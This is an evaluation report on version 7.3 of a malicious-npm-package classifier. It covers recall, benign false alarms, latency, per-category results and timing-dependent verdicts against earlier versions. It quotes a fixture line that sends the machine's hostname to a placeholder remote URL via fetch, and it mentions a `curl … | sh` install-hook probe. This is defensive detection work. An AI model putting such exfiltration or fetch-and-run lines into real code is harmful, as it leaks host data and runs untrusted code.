# Stage 2 v7.3: standalone test on the v3–v7.2 test sets (2026-12-15)

## What was run

Stage 2 v7.3 keeps v7.2's three tiers: Nano-Scout, Beast-Verifier and the 398M Titan-Judge. New in v7.3:
- the de-obfuscator decodes short hex and base64 strings and replaces the raw strings in the host file with `[DECODED_HEX]` / `[DECODED_B64]`;
- a Beast top-2 benign exit (`tier2_beast_fast_benign`);
- Titan runs only when the Beast score is in [0.30, 0.70], on at most 2 windows, with a 1,500 ms time budget;
- a 48-window cap (v7.2: 96).

Its shipped threshold is 0.50. It scored every package directly, with no Stage 1 gate, on the same 3-vCPU Debian server and the same sets as the v3–v7.2 tests:

| Set | Packages |
|---|---|
| `known` (malicious) | 11,050 |
| `new` (malicious) | 9,085 |
| `benign` | 2,549 |

- **Install.** The model was installed with v7.3's `install_model.sh` into a copy of the v7.3 folder at `~/pg-v73/v7.3/`, because the installer writes `model_int8/` next to itself and files may not be added to `stage 2 LLM Model/`. The archive SHA-256 (`2c3d0153…`) and the SHA-256 of all seven bundle files match `MODEL_DOWNLOAD.md`. The bundled `best_threshold.json` is byte-identical to the one in the repository.
- **Self-test and unit tests.** `stage2_filter.py --self-test` passes 31/31. `test_v7_3_local.py` passes 5/5; it needs the `onnx` package, so it was run from a separate virtual environment (`~/pg-v73/venv-unittest`) that leaves the scoring environment unchanged.
- **Scoring.** Packages were read with v7.3's own `package_dir_to_record()` and scored one at a time through `predict_record_detailed()` with 3 ONNX threads and the window cache off.
- **Harness.** `~/pg-test-sets/diag73/flaw_check_v73.py score probes hooks transforms report`. This is the v7.2 harness pointed at v7.3, with v7.2 added as a comparison column, peak memory recorded, and one extra benign transform (`t4_eval_hex`, from the v7.3 README). The transforms, hook list and seeds are unchanged. Raw rows are in `~/pg-test-sets/diag73/`.
- **Follow-up checks.** Also in `~/pg-test-sets/diag73/`:
  - `v72_eval_hex.py` scores v7.2 on `t4_eval_hex`, so that row has a v7.2 figure;
  - `titan_timeout_check.py` rescores Titan-routed packages with and without the Titan time budget.
- **Run time.** Scoring took 10.0 hours (v7.2: 11.9 h). The hooks test took 1.1 hours and the transform tests 8.9 hours.
- **Other load.** A Jellyfin media server on the same host started at 17:42 on 2026-12-14, 3.6 hours into scoring, and used about half a core from then on. All benign packages and the first ~2,300 `known` packages were scored before then. The latency of each tier shows no consistent shift before and after that point, but malware latencies may be slightly high.
- **Comparisons.** v3, v6, v7, v7.1 and v7.2 figures come from their stored full-set runs, and v5 figures from its stratified sample. Categories come from `test-sets/manifest_*.json`; 7 packages do not map to a category and are only counted in the totals.

**How cascade exits are counted.** As in v7.1 and v7.2, a Scout exit reports a probability pinned to the run's threshold. In every threshold column, a Scout exit therefore keeps its verdict, and only Beast or Titan scores are compared against the threshold. The new Beast fast-benign exit only fires below 0.30, so it is not flagged at any threshold in the tables.

**Stub fixtures.** As in the v7.2 test, "without stubs" excludes the 1,200 harmless stubs: `known/encoded_loader` (600), `new/eval_decode` (300) and `new/hex_loader` (300). Each decodes to `"use strict"; const fixture = "pg-fixture-…"; module.exports = { fixture, ok: true };` and does nothing else. None of them makes a network call.

The v7.3 README treats 1,800 more packages as harmless stubs: `known/multi_stage` (600), `known/padded_loader` (600), `new/obfuscated_loader` (300) and `new/obfuscated` (300). Their encoded payload is the same harmless fixture, but every one of the 1,800 host files also makes a network call:
- `obfuscated` reads `os.hostname()` and sends it to a remote URL (`fetch("https://cdn.example.invalid/p?x=" + hostname)`);
- `multi_stage` and `obfuscated_loader` beacon to a "next stage" URL after the `eval`;
- `padded_loader` does the same behind 640 padding functions.

These are malicious behaviour in the host file, not harmless wrappers, so this report counts them as malware. The README's 3,000-package figure is shown alongside for comparison.

Limits:
- This tests Stage 2 alone, not the full pipeline.
- The benign set still has no install scripts, so the hook test adds hooks to benign packages.
- Training was not rerun.
- Peak memory was measured for the whole harness process, not for the model alone.

## Result

| | v3 (0.62) | v6 (0.945) | v7 (0.50) | v7.1 (0.50) | v7.2 (0.50) | **v7.3 (0.50)** | v7.3 (0.62) |
|---|---|---|---|---|---|---|---|
| `known` recall | 8,822 (79.8%) | 9,508 (86.0%) | 10,154 (91.9%) | 9,386 (84.9%) | 9,336 (84.5%) | **8,002 (72.4%)** | 7,900 (71.5%) |
| `new` recall | 7,696 (84.7%) | 7,786 (85.7%) | 8,440 (92.9%) | 8,586 (94.5%) | 8,478 (93.3%) | **7,468 (82.2%)** | 7,355 (81.0%) |
| All malicious (20,135) | 16,518 (82.0%) | 17,294 (85.9%) | 18,594 (92.3%) | 17,972 (89.3%) | 17,814 (88.5%) | **15,470 (76.8%)** | 15,255 (75.8%) |
| `known` without stubs (10,450) | — | — | 9,554 (91.4%) | 9,386 (89.8%) | 9,336 (89.3%) | **8,002 (76.6%)** | 7,900 (75.6%) |
| `new` without stubs (8,485) | — | — | 7,840 (92.4%) | 8,252 (97.3%) | 8,237 (97.1%) | **7,468 (88.0%)** | 7,355 (86.7%) |
| All malicious without stubs (18,935) | — | — | 17,394 (91.9%) | 17,638 (93.2%) | 17,573 (92.8%) | **15,470 (81.7%)** | 15,255 (80.6%) |
| Stub fixtures flagged (1,200) | — | — | 1,200 | 334 | 241 | **0** | 0 |
| **Benign flagged (2,549)** | 390 (15.3%) | 87 (3.41%) | 29 (1.14%) | 22 (0.86%) | 11 (0.43%) | **24 (0.94%)** | 15 (0.59%) |
| AUC | 0.886 | 0.978 | 0.991 | 0.980 | 0.981 | **0.950** | 0.950 |
| Median latency per package | 844 ms | 69 ms | 171 ms | 204 ms | 360 ms | **410 ms** | 410 ms |
| Benign median latency | — | 305 ms | 875 ms | 1,713 ms | 1,733 ms | **2,842 ms** | 2,842 ms |

AUC by set: `known` 0.940, `new` 0.963. Median probability: benign 0.023, malicious 0.957.

**v7.3 is worse than v7.2 on both axes.** It catches 2,103 fewer real malware packages (81.7% against 92.8% without stubs), and it flags 24 benign packages against v7.2's 11. Its clear gains are on wrapped and renamed benign code:
- none of the 1,200 stub fixtures are flagged;
- benign code behind `eval(Buffer.from(…,"hex"))` is flagged 1.6% of the time (v7.2: 55.4%);
- T2-renamed benign code is flagged 5.4% of the time (v7.2: 39.2%).

On the exact v5 sample (1,350 malicious, 500 benign):

| | Malicious flagged | Benign flagged |
|---|---|---|
| v5 at 0.62 | 1,267 (93.9%) | 140 (28.0%) |
| v6 at 0.945 | 1,165 (86.3%) | 18 (3.6%) |
| v7 at 0.50 | 1,260 (93.3%) | 8 (1.6%) |
| v7.1 at 0.50 | 1,238 (91.7%) | 3 (0.6%) |
| v7.2 at 0.50 | 1,213 (89.9%) | 0 (0%) |
| **v7.3 at 0.50** | **1,048 (77.6%)** | **5 (1.0%)** |
| v7.3 at 0.62 | 1,025 (75.9%) | 3 (0.6%) |

v7.3 AUC on this sample is 0.953 (v7.2: 0.990).

### Published v7.3 figures

| README claim | Measured | Reproduces? |
|---|---|---|
| Benign false alarms: 17 at 0.50, 11 at 0.62, 9 at 0.70, 4 at 0.80 | 24, 15, 11, 3 | **No** (0.80 only) |
| Real-malware recall without the 3 stub categories 81.34% | 81.70% | Yes |
| Recall without all 7 "stub" categories 89.88%, 0/3,000 flagged | 90.21%, **12/3,000** flagged | Recall yes; the 12 flagged are network-calling fixtures |
| 0/1,200 primary stubs flagged | 0/1,200 | Yes |
| ROC-AUC 0.94885 | 0.95040 | Yes |
| Scout malware exits 8,081, 0 benign | 8,070, 0 benign | Yes |
| Scout benign exits clear 17 malware (all `known`) | 17 (all `known`) | Yes |
| Titan runs on 10.95% (2,484) | 11.6% (2,632) | Yes (close) |
| 31/31 self-test, 0/14 benign hook probes | 31/31, 0/14 | Yes |
| `common.py` T2-renamed benign 4/500 (0.8%) | 27/500 (5.4%) | **No** |
| v7.2 baseline for `t4_eval_hex` benign: 1.4% | v7.2: 277/500 (55.4%) | **No** (v7.3 itself: 8/500, 1.6%) |
| `_0x` identifiers 1/500 (0.2%) | 17/500 (3.4%) | **No** |
| Every `common.py` benign transform below 1.0% | 0.8–1.6% on 9 transforms; T2 5.4%, `_0x` 3.4% | **No** |
| Median latency 178 ms mixed / 594 ms benign | 410 ms / 2,842 ms | **No** (2.3× and 4.8× slower) |
| Peak RAM 819 MB (Linux `VmHWM`, 3 threads) | 2,009 MB peak RSS of the whole harness process | Not measured like for like |
| v7.2 baseline: 24 benign false alarms, 1,200/1,200 stubs flagged | v7.2 measured 11 and 241/1,200 ([`STAGE2_V7_2_RESULTS.md`](STAGE2_V7_2_RESULTS.md)) | **No** |

The README's recall figures reproduce. Its benign, transform and latency figures do not, and the v7.2 baseline it compares against is not the one measured on this server.

### Operating points (all 22,684 packages)

| Threshold | Benign flagged | Recall (all) | `known` | `new` | Recall without stubs | Precision |
|---|---|---|---|---|---|---|
| 0.30 | 44 (1.73%) | 79.4% | 75.7% | 83.9% | 84.4% | 99.73% |
| 0.40 | 33 (1.29%) | 77.9% | 73.3% | 83.4% | 82.8% | 99.79% |
| **0.50** | **24 (0.94%)** | **76.8%** | **72.4%** | **82.2%** | **81.7%** | **99.85%** |
| 0.62 | 15 (0.59%) | 75.8% | 71.5% | 81.0% | 80.6% | 99.90% |
| 0.70 | 11 (0.43%) | 75.2% | 70.8% | 80.7% | 80.0% | 99.93% |
| 0.80 | 3 (0.12%) | 66.5% | 57.2% | 77.8% | 70.7% | 99.98% |
| 0.90 | 0 | 56.7% | 51.2% | 63.4% | 60.3% | 100% |
| 0.945 | 0 | 51.5% | 47.3% | 56.5% | 54.7% | 100% |

| Benign false-alarm rate | v6 recall | v7 recall | v7.1 recall | v7.2 recall | **v7.3 recall** |
|---|---|---|---|---|---|
| 1.0% | 75.5% | 92.2% | 89.4% | 90.6% | **77.0%** |
| 2.2% | 82.3% | 93.6% | 91.4% | 92.0% | **80.1%** |
| 2.4% | 83.3% | 94.3% | 91.5% | 92.3% | **80.4%** |
| 5.0% | 88.8% | 97.2% | 93.4% | 93.3% | **83.5%** |

These rows are ranked by probability alone, with stubs included. v7 flags all 1,200 stubs, which raises its figures by up to 6 points.

**Matched false-alarm comparison with v7.2** (stubs removed):

| False alarms | v7.2 | v7.3 |
|---|---|---|
| 11 benign | **92.8%** (at 0.50) | 80.0% (at 0.70) |
| 15–19 benign | **93.6%** (19 at 0.40) | 80.6% (15 at 0.62) |
| 0 benign | **78.7%** (at 0.80) | 60.3% (at 0.90) |

At every matched false-alarm rate, v7.3 catches 12–18 points less real malware than v7.2.

### Cascade tiers

| Tier | Benign | `known` | `new` | Flagged (benign / `known` / `new`) | Median latency | Mean | p95 |
|---|---|---|---|---|---|---|---|
| Scout benign exit | 43 (1.7%) | 17 | 0 | 0 / 0 / 0 | 63 ms | 133 ms | 385 ms |
| Scout malware exit | 0 | 3,736 | 4,334 | 0 / 3,736 / 4,334 | 101 ms | 146 ms | 440 ms |
| Beast, top window only | 0 | 269 | 470 | 0 / 269 / 470 | 415 ms | 535 ms | 1,128 ms |
| Beast fast-benign exit (new) | 212 (8.3%) | 6 | 0 | 0 / 0 / 0 | 1,048 ms | 1,453 ms | 3,713 ms |
| Beast + MIL | 2,213 (86.8%) | 4,846 | 3,906 | 8 / 2,726 / 2,470 | 705 ms | 1,795 ms | 5,841 ms |
| **Titan-Judge** | **81 (3.2%)** | **2,176 (19.7%)** | **375 (4.1%)** | **16 / 1,271 / 194** | **5,190 ms** | **5,400 ms** | **9,945 ms** |

- **Titan runs far less often.** It decided 2,632 packages (11.6%), against v7.2's 7,728 (34.1%). It takes 14,214 of 35,794 seconds of model time (40%; v7.2: 75%).
- **The Scout benign exit almost never fires on benign code.** It cleared 43 benign packages (v7.2: 1,057), so 87% of benign packages now go through the full Beast + MIL tier. This is why benign latency rose from 1,733 ms to 2,842 ms even though Titan runs less.
- **The Scout benign exit now clears 17 malware packages** (v7.2: 224), all `known`.
- **Titan decides 16 of the 24 benign false alarms**, and Beast + MIL the other 8. Titan flags 16 of the 81 benign packages it sees (20%).
- **The Scout malware exit makes no mistakes.** It fired on 8,070 malicious packages and no benign ones.

### Titan verdicts depend on timing

Titan stops after its first window when 1,500 ms have passed, so whether it scores a second window depends on CPU speed and load. `titan_timeout_check.py` rescored 481 Titan-routed packages (all 81 benign and 400 random malicious) twice: once as shipped, and once with the time budget off (`judge_timeout_ms = 0`).

| Titan-routed packages (481) | Full run | Rerun, as shipped | Time budget off |
|---|---|---|---|
| Benign flagged (of 81) | 16 | 16 | **8** |
| Malicious flagged (of 400) | 220 | 212 | **201** |
| Verdicts that differ from the full run | — | **10** (2.1%) | 35 (7.3%) |
| Probabilities that moved by more than 0.001 | — | 139 | 310 |

- **The same package can get a different verdict on a rerun.** 10 of 481 verdicts flipped with the same model, settings and machine (7 `known` and 1 `new` cleared, 1 benign flagged and 1 cleared). The largest probability change was 0.49.
- **Without the budget, Titan is more lenient in both directions.** Benign false alarms among Titan packages halve (16 to 8), and 19 more malicious packages are cleared. The README's figures, measured on a faster CPU, would mostly reflect the no-budget behaviour.
- **Verdicts are not reproducible across machines.** A Stage 2 verdict should not depend on how busy the host is. The budget should count windows rather than milliseconds, or be removed.

### Probes and self-test

| Probe | v7.1 | v7.2 | **v7.3** |
|---|---|---|---|
| `A-hook-with-dev-word` (malicious `curl … \| sh` install hook) | 0.778, flagged | 0.325 (Titan), missed | **0.895 (Beast + MIL), flagged** |
| `B-browser-beacon` (malicious) | 0.975, flagged | 0.974, flagged | 0.963, flagged |
| `C-split-require` (malicious) | 0.981, flagged | 0.981, flagged | 0.975, flagged |
| `D-benign-git-helper` (benign) | 0.003, clean | 0.003, clean | 0.003, clean |
| Shipped self-test | 20/20 | 22/22 | **31/31** |
| `test_v7_3_local.py` | — | not run | **5/5** |

v7.2's `A-hook-with-dev-word` regression is fixed.

### Benign false alarms at 0.50

The 24 benign packages flagged, highest first, with the v7.2 score in brackets:

`northern_albatross_amethyst-33` 0.857 (0.716, also a v7.2 false alarm), `@fingerprintjs/fingerprintjs` 0.842 (0.121), `controversial_kangaroo_pink-66` 0.818 (0.780, also v7.2), `subordinate` 0.790 (0.326), `respawn-cluster-service` 0.765 (0.404), `@antv/g-canvas` 0.758 (0.311), `mail-xmr` 0.744 (0.317), `systeminformation` 0.723 (0.238), `think-websocket` 0.716 (0.189), `benchmark-octane2` 0.708 (0.042), `mcp-word-bridge` 0.703 (0.250), `@tailwindcss/line-clamp` 0.689 (0.091), `socket-serializer` 0.667 (0.281), `@tailwindcss/typography` 0.658 (0.491), `log4js` 0.648 (0.513, also v7.2), `pm2-axon` 0.606 (0.238), `bunyan-debug-stream` 0.579 (0.320), `@applitools/css-tree` 0.570 (0.084), `websocket-iterator` 0.552 (0.234), `podasync-websocket` 0.548 (0.153), `url` 0.522 (0.426), `point-in-polygon-hao` 0.510 (0.103), `quick-mongo-super` 0.509 (0.195) and `multicast-dns` 0.501 (0.312).

- **21 are new against v7.2.** Only 3 of v7.2's 11 false alarms remain.
- **6 of v7.1's false alarms are back** after v7.2 had fixed them: `subordinate`, `respawn-cluster-service`, `mail-xmr`, `think-websocket`, `mcp-word-bridge` and `url`.
- **v7.2's other 8 false alarms are fixed.** They now score:
  - `@orama/orama` 0.228, `cryptocurrency-address-validator` 0.475, `encoding-japanese` 0.167, `geo-targeting-component` 0.226;
  - `iframe-resizer` 0.087, `node-oauth1` 0.157, `swarm-js` 0.402, `ticr` 0.131.
- **The held-out packages named in v7's patch scripts stay below the threshold:** `decode-jwt` 0.029, `launch-pack-core` 0.421, `hawk` 0.167 and `shell-history` 0.114.

Benign packages flagged, by v3/v5 rule feature:

| Feature in benign package | Packages | v3 | v6 | v7 | v7.1 | v7.2 | **v7.3** |
|---|---|---|---|---|---|---|---|
| `exec`/`spawn`/`child_process` | 396 | 196 | 26 | 15 | 11 | 7 | **11** |
| `axios`/`fetch(`/`discord`/`telegram`/`webhook` | 157 | 93 | 7 | 3 | 1 | 0 | **3** |
| `eval`/`new Function`/`atob`/`base64` | 301 | 99 | 25 | 7 | 5 | 5 | **2** |
| AST de-obfuscator decoded literals | 455 | 132 | 21 | 12 | 4 | 3 | **8** |
| `while (true)` | 81 | 26 | 3 | 0 | 0 | 0 | **1** |
| Rare-TLD URL | 19 | 7 | 2 | 0 | 0 | 0 | **0** |
| "Trojan" words | 11 | 5 | 0 | 0 | 0 | 0 | **0** |
| `git rev-parse` | 6 | 5 | 0 | 0 | 0 | 0 | **0** |

### Agreement with earlier versions

| Set | Caught by v7.2 only | Caught by v7.3 only | Caught by v7.1 only | Caught by v7.3 but not v7.1 |
|---|---|---|---|---|
| benign (false alarms) | 8 | 21 | 14 | 16 |
| `known` | 1,490 | 156 | 1,540 | 156 |
| `new` | 1,031 | 21 | 1,127 | 9 |

## Results per category

Sorted by the change against v7.2, largest loss first.

| Set | Category | Packages | v7 at 0.50 | v7.1 at 0.50 | v7.2 at 0.50 | **v7.3 at 0.50** | v7.3 at 0.62 | v7.3 − v7.2 |
|---|---|---|---|---|---|---|---|---|
| new | `obfuscated_loader` (beacons after `eval`) | 300 | 100.0% | 97.0% | 100.0% | **0.0%** | 0.0% | −100.0 |
| known | `multi_stage` (beacons after `eval`) | 600 | 100.0% | 100.0% | 100.0% | **0.2%** | 0.0% | −99.8 |
| known | `padded_loader` (beacons after `eval`) | 600 | 100.0% | 99.8% | 100.0% | **0.5%** | 0.0% | −99.5 |
| new | `obfuscated` (sends hostname) | 300 | 100.0% | 99.7% | 100.0% | **2.7%** | 0.7% | −97.3 |
| new | `hex_loader` (stub, should be 0) | 300 | 100.0% | 100.0% | 75.0% | **0.0%** | 0.0% | −75.0 |
| new | `split_payload` | 300 | 100.0% | 99.7% | 100.0% | **35.7%** | 5.3% | −64.3 |
| known | `T2_rename` | 530 | 94.0% | 89.6% | 84.5% | **56.4%** | 53.0% | −28.1 |
| known | `payload_hex` | 265 | 100.0% | 84.2% | 78.9% | **61.1%** | 59.2% | −17.7 |
| known | `payload_base64` | 265 | 99.6% | 66.8% | 70.6% | **59.2%** | 57.4% | −11.3 |
| new | `eval_decode` (stub, should be 0) | 300 | 100.0% | 11.3% | 5.3% | **0.0%** | 0.0% | −5.3 |
| known | `T4_base64` | 530 | 100.0% | 85.3% | 82.1% | **81.1%** | 78.7% | −0.9 |
| known | `encoded_loader` (stub, should be 0) | 600 | 100.0% | 0.0% | 0.0% | **0.0%** | 0.0% | 0 |
| new | `mal_stream` | 899 | 81.3% | 89.2% | 88.2% | **88.4%** | 88.1% | +0.2 |
| new | `mal_scripts` | 299 | 78.9% | 90.0% | 89.0% | **90.0%** | 89.0% | +1.0 |
| known | `mal_newver` | 498 | 79.1% | 86.3% | 85.3% | **86.3%** | 84.9% | +1.0 |
| known | `mal_newname` | 2,497 | 91.7% | 85.6% | 86.4% | **87.9%** | 87.7% | +1.5 |
| new | `mal_encoded` | 400 | 66.5% | 85.8% | 83.8% | **85.2%** | 83.5% | +1.5 |
| known | `mal_scripts` | 479 | 87.7% | 92.3% | 90.2% | **91.9%** | 91.9% | +1.7 |
| new | `mal_shape` | 284 | 76.1% | 86.6% | 84.5% | **86.3%** | 85.9% | +1.8 |
| known | `mal_known` | 722 | 84.5% | 84.3% | 83.4% | **85.2%** | 83.2% | +1.8 |
| known | `T3_padding` | 530 | 50.9% | 79.4% | 79.2% | **81.7%** | 78.5% | +2.5 |
| known | `T1_format` | 530 | 77.4% | 78.7% | 78.7% | **81.9%** | 79.2% | +3.2 |
| | 23 more categories | 8,100 | — | 100.0% | 100.0% | **100.0%** | 99.3–100% | 0 |

The 23 categories at 100% in v7.1, v7.2 and v7.3 at 0.50 are the v7.2 test's 24 less `known/multi_stage`:
- **`known`:** `dropper`, `install_scripts`, `stealer` and `typosquat`.
- **`new`:** the 19 behavioural categories from `credential_harvest` to `webhook_exec`.

At 0.62 only `stream_clone` drops, to 99.3%. The 7 packages with no category are all caught at 0.50.

**What went wrong: a payload that decodes to something harmless now clears the whole package.**
- **1,800 network-calling fixtures are missed.** In `multi_stage`, `padded_loader`, `obfuscated_loader` and `obfuscated`, all 1,800 packages produce a `#decoded` window, and v7.3 clears almost all of them:

  | Category | Tier | Median score |
  |---|---|---|
  | `multi_stage` | all 600 go to Titan | 0.275 |
  | `padded_loader`, `obfuscated_loader`, `obfuscated` | Beast + MIL | 0.10–0.13 |

  v7.2 caught all 1,800. The same change correctly clears the 1,200 stubs, which have no network call. The model has learnt "harmless decoded payload ⇒ benign package" rather than "this wrapper is not evidence on its own", so the `fetch(…)` beside the `eval` no longer counts. The changelog's training set adds "450 harmless decoded stubs (1.2× weight)" but lists no wrapper that decodes to a harmless payload while the host file beacons, so this case had nothing to learn from.
- **`split_payload` falls from 100% to 35.7%** (5.3% at 0.62). 239 of its 300 packages go to Titan, and the median score is 0.461, just under the threshold. The v7.3 changelog reports the same figure (35.33%) as a "known trade-off" of tightening Titan's `cal_bias` from 0.74 to 1.37.
- **`T2_rename`, `payload_hex` and `payload_base64` lose 11–28 points.** The changelog also reports the `T2_rename` loss (57.74%).
- **Small gains on real packages.** Every `mal_*` category and `T1_format`/`T3_padding` gain 0.2 to 3.2 points.

## Stress tests

### Transformed benign code (v5 benign sample, 500 packages)

The test generator's own transforms (`common.py`), with the same seeds as the v7–v7.2 tests:

| Benign sample (500) | v7 (0.50) | v7.1 (0.50) | v7.2 (0.50) | **v7.3 (0.50)** | v7.3 (0.62) | v7.3 median | README claim |
|---|---|---|---|---|---|---|---|
| Unchanged | 8 (1.6%) | 3 (0.6%) | 0 (0%) | **5 (1.0%)** | 3 | 0.024 | 3 (0.6%) |
| T1: `/* reformatted */` + indent | 5 (1.0%) | 3 (0.6%) | 0 (0%) | **7 (1.4%)** | 3 | 0.028 | 2 (0.4%) |
| T1: indent only | 5 (1.0%) | 3 (0.6%) | 0 (0%) | **5 (1.0%)** | 3 | 0.027 | — |
| T2: identifiers, strings, numbers renamed | 367 (73.4%) | 298 (59.6%) | 196 (39.2%) | **27 (5.4%)** | 26 | 0.127 | 4 (0.8%) |
| T3: 320 `_pg_pad_N` functions on each side | 5 (1.0%) | 5 (1.0%) | 1 (0.2%) | **4 (0.8%)** | 2 | 0.032 | 2 (0.4%) |
| T3 without the `/* padded */` line | 7 (1.4%) | 7 (1.4%) | 2 (0.4%) | **4 (0.8%)** | 2 | 0.034 | — |
| T3 shape with neutral function names | 1 (0.2%) | 10 (2.0%) | 0 (0%) | **4 (0.8%)** | 3 | 0.047 | — |
| 10 `_pg_pad_N` functions in front | 8 (1.6%) | 7 (1.4%) | 3 (0.6%) | **5 (1.0%)** | 4 | 0.032 | — |
| 1 `_pg_pad_N` function in front | 8 (1.6%) | 3 (0.6%) | 0 (0%) | **5 (1.0%)** | 3 | 0.027 | — |
| T4: whole file behind `eval(Buffer.from(…,"base64"))` | 496 (99.2%) | 16 (3.2%) | 8 (1.6%) | **5 (1.0%)** | 4 | 0.029 | 3 (0.6%) |
| T4: whole file behind `eval(Buffer.from(…,"hex"))` (new) | — | — | 277 (55.4%) | **8 (1.6%)** | 7 | 0.031 | 4 (0.8%) |
| Identifiers renamed to `_0x…` names | 268 (53.6%) | 90 (18.0%) | 22 (4.4%) | **17 (3.4%)** | 11 | 0.199 | 1 (0.2%) |

- **The hex-wrapper shortcut is fixed on benign code.** v7.2 flags 277 of 500 benign packages (55.4%; 189 at 0.62) once the file is wrapped in `eval(Buffer.from(…,"hex"))`. v7.3 flags 8 (1.6%). The README lists v7.2 at 1.4% for this transform, which does not reproduce. v7.2 was scored on this transform afterwards with `v72_eval_hex.py`, on the same 500 packages.
- **The renaming shortcut is mostly fixed.** T2-renamed benign code falls from 39.2% to 5.4% flagged, and the median score from 0.354 to 0.127. That is still 7× the README's 0.8%.
- **`_0x` names barely move.** They fall from 4.4% to 3.4%, and the median score (0.199) is still 8× that of unchanged code.
- **Every other transform is no worse than the untransformed sample.** The sample itself is now flagged 5 times out of 500 (v7.2: 0), so v7.3 scores worse on all formatting and padding variants than v7.2, which scored 0–0.6% on them.

### Malware with the transform undone

| Malware | Version | As shipped | Marker removed | Marker and padding removed |
|---|---|---|---|---|
| `T1_format` (530) | v7.1 | 417 (78.7%) | 424 (80.0%) | — |
| | v7.2 | 417 (78.7%) | 423 (79.8%) | — |
| | **v7.3** | **434 (81.9%)** | **433 (81.7%)** | — |
| `T3_padding` (530) | v7.1 | 421 (79.4%) | 424 (80.0%) | 421 (79.4%) |
| | v7.2 | 420 (79.2%) | 427 (80.6%) | 416 (78.5%) |
| | **v7.3** | **433 (81.7%)** | **429 (80.9%)** | **437 (82.5%)** |

At 0.62, v7.3 catches 420 and 424 `T1_format` packages (as shipped / marker removed), and 416, 418 and 424 `T3_padding` packages (as shipped / marker removed / marker and padding removed).

Padding and comment markers still do not hide the payload; recall moves by at most 8 packages.

### Install hooks

| | v7.1 | v7.2 | **v7.3** |
|---|---|---|---|
| 14 common benign hooks on a small benign file | 0 (0.0006–0.0007) | 0 (0.0006–0.0007) | **0 (0.0009–0.0013)** |
| 500 benign sample packages, no hook added | 3 | 0 | **5** (median 0.024) |
| Same 500 with a random benign hook added | 2 | 0 | **2** (median 0.011) |

As in v7.2, adding a benign hook lowers the median score.

### Coverage

| | Benign | Malicious |
|---|---|---|
| Mean windows built per package | 17.5 (v7.2: 22.7) | 4.5 |
| Median share of code characters inside windows | 95.5% (v7.2: 97.2%) | 91.6% (v7.2: 93.9%) |
| Packages with more than 8 windows (at most 8 reach the Beast; v7.2 passed 12) | 1,331 (52.2%) | 1,730 (8.6%) |
| Packages hitting the new 48-window cap | 456 (17.9%) | 118 (0.6%) |
| Packages with more than 128 code files | 32 | 0 |

The window cap was halved from 96 to 48, so 456 benign packages (v7.2: 150 at 96) have code that no tier ever sees. Half of all benign packages also have more windows than the Beast scores.

### Memory

Peak resident memory of the whole harness process over the 22,684-package run was 2,009 MB. That includes the harness's own bookkeeping, so it is an upper bound and is not comparable to the README's 819 MB, which was measured for one model process. It stays below the 3.0 GB ceiling.

## Status against the v7.2 problems

| # | Problem in v7.2 ([`stage2-v7.3-suggestions.md`](stage2-v7.3-suggestions.md)) | v7.3 measured | Status |
|---|---|---|---|
| 1 | Renaming shortcut (T2 39.2%, `_0x` 4.4%) | T2 5.4%, `_0x` 3.4% | **Mostly fixed** (T2); `_0x` barely changed |
| 2 | Hex-wrapper shortcut (225/300 `hex_loader` stubs flagged; 277/500 benign packages behind `eval(hex)`) | 0/1,200 stubs; 8/500 benign behind `eval(hex)` | **Fixed**, but it now also clears 1,800 wrapped packages that make network calls |
| 3 | Scout benign exit clears 224 malware packages | Clears 17 | **Fixed** |
| 4 | `known` regressions (`payload_hex`, `T4_base64`, `T2_rename`) | −17.7, −0.9 and −28.1 points against v7.2 | **Worse** |
| 5 | Latency 2–3× above the published figure; Titan 75% of compute | Titan 40% of compute, but median 410 ms and benign median 2,842 ms (published 178 / 594 ms) | **Worse** overall |
| 6 | Titan runs on 34% of packages | 11.6% | **Fixed** |
| 7 | `A-hook-with-dev-word` missed | Flagged at 0.895 | **Fixed** |
| 8 | Benign false alarms (11) | 24 | **Regressed** |

New in v7.3:
- **1,800 network-calling fixtures are missed.** `multi_stage`, `padded_loader`, `obfuscated_loader` and `obfuscated` fall from about 100% to 0–3%, because their decoded payload is harmless.
- **`split_payload` falls from 100% to 35.7%**, after Titan's calibration was tightened.
- **Real-malware recall drops from 92.8% to 81.7%**, and AUC from 0.981 to 0.950.
- **Benign false alarms more than double, from 11 to 24.** 21 of the 24 are new, and 6 are v7.1 false alarms that v7.2 had fixed.
- **The 48-window cap leaves code unseen in 18% of benign packages.**
- **Verdicts depend on CPU timing.** Rescoring the same Titan-routed packages changes 2.1% of verdicts because of the 1,500 ms Titan budget.

**Recommendation.** v7.2 is the better model on this test set at every threshold and every matched false-alarm rate. Keep v7.2 as the Stage 2 default until a v7.3 successor:
- treats a harmless decoded payload as neutral rather than as evidence of a benign package, and adds training examples where a harmless wrapper sits next to a network beacon;
- restores `split_payload`, `T2_rename` and `payload_hex` recall;
- replaces Titan's 1,500 ms budget with a fixed window count, so that verdicts are reproducible;
- reports its benign false alarms and latency on this server's sets.
